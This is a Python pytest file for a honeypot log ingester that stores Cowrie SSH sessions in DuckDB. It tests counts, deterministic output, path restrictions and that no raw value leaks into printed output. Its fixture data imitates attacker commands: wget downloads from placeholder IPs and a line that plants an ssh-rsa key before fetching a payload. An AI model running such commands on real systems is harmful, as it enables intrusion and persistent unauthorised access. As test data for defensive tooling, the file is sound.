import gzip
import subprocess
import sys

import duckdb
import pytest

from conftest import ROOT
from helpers import good
from threatloom import ingest

KEY = "test-key-" + "k" * 32
FILE_EVENT = "cowrie.session.file_download"
TABLES = ("templates", "sessions", "artefacts", "session_artefacts", "rejects")


@pytest.fixture
def data(tmp_path, monkeypatch):
    """A temporary project: logs in in/, output allowed in data/ only."""
    monkeypatch.setattr(ingest, "DATA_DIR", tmp_path / "data")
    monkeypatch.setenv("THREATLOOM_HASH_KEY", KEY)
    (tmp_path / "in").mkdir()
    return tmp_path


def write(folder, name, *lines):
    (folder / name).write_bytes(gzip.compress(b"".join(lines)))


def fill(folder, files=3):
    for n in range(files):
        write(folder, f"{n}.json.gz", good(session=f"s{n}", input="id"), good(session=f"s{n}", input=f"wget http://1.2.3.{n + 1}/a"),
              good(eventid="cowrie.client.kex"), good(session=f"t{n}", eventid=FILE_EVENT, shasum="a" * 64), good(session=f"t{n}", input="w"))


def run(data, *extra, out="data/x.duckdb"):
    return ingest.main(["ingest", str(data / "in"), "--out", str(data / out), "--workers", "1", *extra])


def dump(db):
    with duckdb.connect(str(db), read_only=True) as con:
        return {t: con.execute(f"SELECT * FROM {t}").fetchall() for t in TABLES}


def test_ingest_builds_database_and_prints_counts_only(data, capsys):
    fill(data / "in")
    assert run(data) == 0
    out = capsys.readouterr().out
    for expected in ("files 3", "events 15", "other events 3", "sessions 6 (0 joined across files)", "templates 2", "artefacts 4", "rejected 0"):
        assert expected in out
    assert "1.2.3" not in out and "wget" not in out
    got = dump(data / "data" / "x.duckdb")
    assert [len(got[t]) for t in TABLES] == [2, 6, 4, 6, 0]


def test_two_runs_give_identical_tables(data):
    fill(data / "in", 5)
    db = data / "data" / "x.duckdb"
    assert run(data) == 0
    first = dump(db)
    assert run(data, "--workers", "4") == 0
    assert dump(db) == first and len(first["sessions"]) == 10


def test_session_across_midnight_is_stored_once(data, capsys):
    write(data / "in", "2020-07-01.json.gz", good(eventid="cowrie.session.connect"), good(input="id"))
    write(data / "in", "2020-07-02.json.gz", good(input="w"), good(eventid="cowrie.session.closed"))
    write(data / "in", "2020-07-03.json.gz", good(session="s2", eventid="cowrie.session.connect"), good(session="s2"))
    assert run(data) == 0
    assert "sessions 2 (1 joined across files)" in capsys.readouterr().out
    first = dump(data / "data" / "x.duckdb")
    assert sorted(t[1] for t in first["templates"]) == ["id", "id w"]
    assert run(data, "--workers", "3") == 0 and dump(data / "data" / "x.duckdb") == first


@pytest.mark.parametrize("key", [None, "", "short"])
def test_missing_or_short_hash_key_stops_before_reading(data, monkeypatch, capsys, key):
    monkeypatch.delenv("THREATLOOM_HASH_KEY") if key is None else monkeypatch.setenv("THREATLOOM_HASH_KEY", key)
    monkeypatch.setattr(ingest, "open_sources", None)
    assert run(data) == 1
    err = capsys.readouterr().err
    assert "THREATLOOM_HASH_KEY" in err and "short" not in err.replace("32", "")


def test_empty_folder_is_an_error(data, capsys):
    assert run(data) == 1
    assert "no events found" in capsys.readouterr().err
    assert not (data / "data" / "x.duckdb").exists()


def test_over_one_percent_rejected_is_an_error(data, capsys):
    fill(data / "in")
    assert run(data) == 0
    before = (data / "data" / "x.duckdb").read_bytes()
    write(data / "in", "9.json.gz", *[good(session=f"z{n}") for n in range(80)], b"{broken\n")
    assert run(data) == 1
    assert "rejected" in capsys.readouterr().err
    assert (data / "data" / "x.duckdb").read_bytes() == before
    assert [f.name for f in (data / "data").iterdir()] == ["x.duckdb"]


@pytest.mark.parametrize("out", ["x.duckdb", "data/../x.duckdb", "in/x.duckdb", "data2/x.duckdb"])
def test_output_outside_data_folder_is_refused(data, capsys, out):
    fill(data / "in")
    before = sorted(data.rglob("*"))
    assert run(data, out=out) == 1
    assert "data" in capsys.readouterr().err and sorted(data.rglob("*")) == before


def test_output_cannot_overwrite_a_log_file(data, capsys):
    (data / "data").mkdir()
    write(data / "data", "logs.zip", good())
    before = (data / "data" / "logs.zip").read_bytes()
    assert run(data, out="data/logs.zip") == 1
    assert ".duckdb" in capsys.readouterr().err and (data / "data" / "logs.zip").read_bytes() == before


PLANTED = dict(src_ip="MARKip", session="MARKsession", username="MARKuser", password="MARKpassword", message="MARKmessage",
               url="http://MARKurl.example/x", shasum="ab12" * 16,
               input="echo ssh-rsa AAAAMARKkey" + "K" * 40 + " MARKcomment; wget http://1.2.3.77/MARKcommand")
SCRIPT = """
import sys
sys.path[:0] = [{root!r}, {tests!r}]
if __name__ == "__main__":
    from pathlib import Path
    import crashes
    from threatloom import ingest, store
    ingest.DATA_DIR = Path({data!r})
    {patch}
    sys.exit(ingest.main(["ingest", {source!r}, "--out", {out!r}, "--workers", "2"]))
"""


@pytest.mark.parametrize("case, patch, code", [
    ("good_run", "", 0),
    ("bad_lines", "", 1),
    ("truncated_gzip", "", 1),
    ("worker_killed", "ingest._work = crashes.die", 1),
    ("worker_crash", "ingest._work = crashes.boom", 1),
    ("crash_inside_reader", "", 1),
    ("database_error", "store._naive_utc = lambda ts: 'SECRETMARK'", 1),
])
def test_no_raw_value_is_ever_printed(data, case, patch, code):
    lines = [good(**{**PLANTED, "session": f"MARKs{n}"}) for n in range(50)] + [good(**{**PLANTED, "eventid": FILE_EVENT})]
    write(data / "in", "1.json.gz", *lines)
    if case == "bad_lines":
        write(data / "in", "2.json.gz", b"{MARKbroken\n", good(**{**PLANTED, "ts": "MARKtime"}), good(**{**PLANTED, "input": ["MARKlist"]}))
    if case == "truncated_gzip":
        whole = (data / "in" / "1.json.gz").read_bytes()
        (data / "in" / "1.json.gz").write_bytes(whole[:-12])
    if case == "crash_inside_reader":
        patch = "import os; os.environ['THREATLOOM_TEST_CRASH'] = '1'"
        (data / "sitecustomize.py").write_text(
            "import os, sys\n"
            "if os.environ.get('THREATLOOM_TEST_CRASH'):\n"
            f"    sys.path[:0] = [{str(ROOT)!r}, {str(ROOT / 'tests')!r}]\n"
            "    import crashes\n    from threatloom import ingest\n    ingest.build_sessions = crashes.boom\n")
    before = {f for f in data.rglob("*") if f.is_file()}
    out = data / "data" / "x.duckdb"
    script = data / "run.py"
    script.write_text(SCRIPT.format(root=str(ROOT), tests=str(ROOT / "tests"), data=str(data / "data"), patch=patch,
                                    source=str(data / "in"), out=str(out)))
    env = {**__import__("os").environ, "PYTHONPATH": str(data), "PYTHONDONTWRITEBYTECODE": "1"}
    done = subprocess.run([sys.executable, str(script)], capture_output=True, text=True, env=env, timeout=60)
    printed = done.stdout + done.stderr
    assert done.returncode == code, case
    assert not any(raw in printed for raw in ("MARK", "ab12ab12", "1.2.3.77", "AAAA", "wget")), case
    assert "Traceback" not in printed and printed.strip()
    assert out.exists() == (code == 0)
    new = {f for f in data.rglob("*") if f.is_file()} - before - {script}
    assert new == ({out} if code == 0 else set())
    if code == 0:
        assert "MARK" not in repr(dump(out)["rejects"]) + repr(dump(out)["sessions"])
